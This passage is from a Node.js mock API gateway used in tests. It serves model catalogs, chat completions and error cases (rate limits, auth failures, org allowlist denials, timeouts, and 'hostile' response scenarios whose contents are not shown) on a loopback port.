        has_more: false,
        next_after: null,
        next_after_id: null,
      });
    }
    return reply(res, 200, { data: [], has_more: false, next_after: null, next_after_id: null });
  }

  if (rest === "/analytics/summary") {
    if (scenario === "usage-json") return reply(res, 200, USAGE_CONTRACT_SUMMARY);
    if (scenario === "usage-empty") return reply(res, 200, USAGE_EMPTY_SUMMARY);
    return reply(res, 404, { error: "not found" });
  }

  if (rest === "/analytics/metrics") {
    if (scenario === "usage-json") {
      return reply(res, 200, { object: "list", data: USAGE_CONTRACT_METRICS });
    }
    return reply(res, 200, { object: "list", data: [] });
  }

  if (rest === "/v1/api.json") {
    const hostile = HOSTILE_SCENARIOS.has(scenario);
    const catalog = hostile
      ? HOSTILE_PUBLIC_CATALOG
      : scenario === "catalog-timeout"
        ? [catalogModel("public-only/model")]
        : SIGNED_IN_CATALOG;
    return reply(res, 200, {
      opencode: {
        models: Object.fromEntries(
          catalog.map((model) => [
            model.id,
            hostile
              ? model
              : {
                  id: model.id,
                  name: model.name,
                  limit: { context: model.context_window, output: model.max_output_tokens },
                },
          ]),
        ),
      },
    });
  }

  if (rest === "/v1/models") {
    if (replyJsonFailure(res, scenario, false)) return;
    if (scenario === "429") return reply429(res);
    if (scenario === "401") return reply401(res);
    if (scenario === "catalog-down") return reply(res, 500, { error: "catalog_unavailable" });
    if (scenario === "context-catalog")
      return reply(res, 200, { object: "list", data: CONTEXT_CATALOG });
    if (scenario === "long-session") {
      // Codex asks with ?client_version= for its own model list; none is served.
      if (url.searchParams.has("client_version")) return reply(res, 200, { models: [] });
      return reply(res, 200, { object: "list", data: LONG_SESSION_CATALOG });
    }
    if (scenario === "vision-catalog")
      return reply(res, 200, { object: "list", data: VISION_CATALOG });
    if (HOSTILE_SCENARIOS.has(scenario)) {
      const signedIn = typeof req.headers.authorization === "string";
      const allowed = scenario === "hostile-catalog" ? ORG_ALLOWED_CATALOG : [];
      return reply(res, 200, {
        object: "list",
        data: signedIn ? allowed : HOSTILE_PUBLIC_CATALOG,
      });
    }
    if (scenario === "org-allowlist-catalog") {
      const signedIn = typeof req.headers.authorization === "string";
      return reply(res, 200, {
        object: "list",
        data: signedIn ? ORG_ALLOWED_CATALOG : ORG_PUBLIC_CATALOG,
      });
    }
    const signedIn = typeof req.headers.authorization === "string";
    const data = signedIn ? SIGNED_IN_CATALOG : CATALOG;
    if (scenario === "catalog-timeout") {
      setTimeout(() => {
        if (!res.destroyed) reply(res, 200, { object: "list", data });
      }, 3500);
      return;
    }
    return reply(res, 200, { object: "list", data });
  }

  if (scenario === "long-session" && rest === "/reset" && req.method === "POST") {
    longSession.reset();
    return reply(res, 200, { reset: true });
  }
  const longWire =
    rest === "/v1/chat/completions" ? "chat" : rest === "/v1/responses" ? "responses" : null;
  if (scenario === "long-session" && longWire !== null && req.method === "POST") {
    handleBody(req, (raw) => {
      let body;
      try {
        body = JSON.parse(raw);
      } catch {
        logRequest(req, url.pathname, raw);
        if (!res.writableEnded) reply(res, 400, { error: { type: "invalid_request_error" } });
        return;
      }
      const turn = longSession.turn(longWire, body, raw);
      logRequest(req, url.pathname, raw, { longSession: turn });
      if (!res.writableEnded) replyLongSession(res, longWire, body, turn);
    });
    return;
  }

  if (rest === "/v1/chat/completions" && req.method === "POST") {
    if (scenario === "429") return reply429(res);
    if (scenario === "401") return reply401(res);
    if (scenario === "model-not-allowed-by-org") {
      return reply(
        res,
        403,
        {
          error: {
            code: "model_not_allowed_by_organization",
            message: "Upstream gateway rejected the selected deployment.",
            type: "permission_error",
          },
        },
        { "X-Request-ID": "req-allowlist-org" },
      );
    }
    if (scenario === "model-not-allowed-by-key") {
      return reply(
        res,
        403,
        {
          error: {
            code: "model_not_allowed_by_api_key",
            message: "Upstream gateway rejected the supplied credential.",
            type: "permission_error",
          },
        },
        { "X-Request-ID": "req-allowlist-key" },
      );
    }
    if (scenario === "forbidden") {
      return reply(
        res,
        403,
        {
          error: {
            code: "access_denied",
            message: "Mock upstream says this action is forbidden.",
            type: "permission_error",
          },
        },
        { "X-Request-ID": "req-forbidden" },
      );
    }
    // catalog-down still serves completions so a configured profile model can send.
    handleBody(req, (raw) => {
      logRequest(req, url.pathname, raw);
      if (res.writableEnded) return;
      let model = "";
      let stream = false;
      try {
        ({ model = "", stream = false } = JSON.parse(raw));
      } catch {
        model = "";
      }
      if (scenario === "hostile-headers" && model === "m/error") {
        return reply(res, 400, { error: { message: HOSTILE_ERROR } }, HOSTILE_HEADERS);
      }
      if (!stream && replyJsonFailure(res, scenario, true)) return;
      if (stream && replySseScenario(res, scenario, model)) return;
      const metricsMode = runMetricsMode(scenario);
      if (metricsMode) return replyRunMetrics(res, model, stream, metricsMode);
      if (scenario === "hostile" && stream) return replyHostileStream(res, model);
      const hostile = scenario === "hostile";
      if (scenario === "hostile-headers" && stream) {
        res.writeHead(200, { "Content-Type": "text/event-stream", ...HOSTILE_HEADERS });
        res.write(
          `data: ${JSON.stringify({ model, choices: [{ index: 0, delta: { content: "ok\n" } }] })}\n\n`,
        );
        res.write(
          `data: ${JSON.stringify({ model, choices: [{ index: 0, delta: {}, finish_reason: "stop" }], usage: { prompt_tokens: 1, completion_tokens: 1 } })}\n\n`,
        );
        return res.end("data: [DONE]\n\n");
      }
      reply(
        res,
        200,
        {
          id: "chatcmpl-mock",
          object: "chat.completion",
          model,
          choices: [
            {
              index: 0,
              message: {
                role: "assistant",
                content: hostile ? HOSTILE_TEXT.join("") : `echo:${model}`,
                ...(hostile ? { reasoning_content: HOSTILE_REASONING.join("") } : {}),
              },
              finish_reason: "stop",
            },
          ],
          usage: { prompt_tokens: 1, completion_tokens: 1, total_tokens: 2 },
        },
        scenario === "hostile-headers" ? HOSTILE_HEADERS : {},
      );
    });
    return;
  }

  reply(res, 404, { error: "not found" });
}

let port = 0;
let host = "127.0.0.1";
for (let i = 2; i < process.argv.length; i += 1) {
  const arg = process.argv[i] ?? "";
  if (arg === "--port") {
    const raw = process.argv[i + 1] ?? "";
    port = Number(raw);
    if (!/^\d+$/.test(raw) || port < 0 || port > 65535) {
      process.stderr.write(`mock-gateway: invalid --port value: ${raw}\n`);
      process.exit(1);
    }
    i += 1;
  } else if (arg === "--host") {
    const value = process.argv[i + 1] ?? "";
    if (value !== "127.0.0.1" && value !== "localhost") {
      process.stderr.write(`mock-gateway: invalid --host value: ${value}\n`);
      process.exit(1);
    }
    host = value;
    i += 1;
  } else if (
    arg === "--label" ||
    arg === "--log" ||
    arg === "--redirect-to" ||
    arg === "--cert" ||
    arg === "--key"
  ) {
    const value = process.argv[i + 1] ?? "";
    if (arg === "--label") label = value;
    else if (arg === "--log") logFile = value;
    else if (arg === "--redirect-to") redirectTo = value;
    else if (arg === "--cert") cert = value;
    else key = value;
    i += 1;
  } else if (arg.startsWith("--port=")) {
    const raw = arg.slice("--port=".length);
    port = Number(raw);
    if (!/^\d+$/.test(raw) || port < 0 || port > 65535) {
      process.stderr.write(`mock-gateway: invalid --port value: ${raw}\n`);
      process.exit(1);
    }
  }
}

const server =
  cert && key
    ? createTlsServer({ cert: readFileSync(cert), key: readFileSync(key) }, handle)
    : createServer(handle);

server.on("error", (error) => {
  process.stderr.write(`mock-gateway: listen failed: ${error.message}\n`);
  process.exit(1);
});

// Undici resolves localhost IPv4-first on some hosts while listen uses the OS
// order. Use the same family so the loopback URL and listener always agree.
if (host === "localhost") setDefaultResultOrder("ipv4first");
server.listen(port, host, () => {
  const address = server.address();
  const actual = address && typeof address === "object" ? address.port : port;
  process.stdout.write(`${JSON.stringify({ port: actual })}\n`);
});
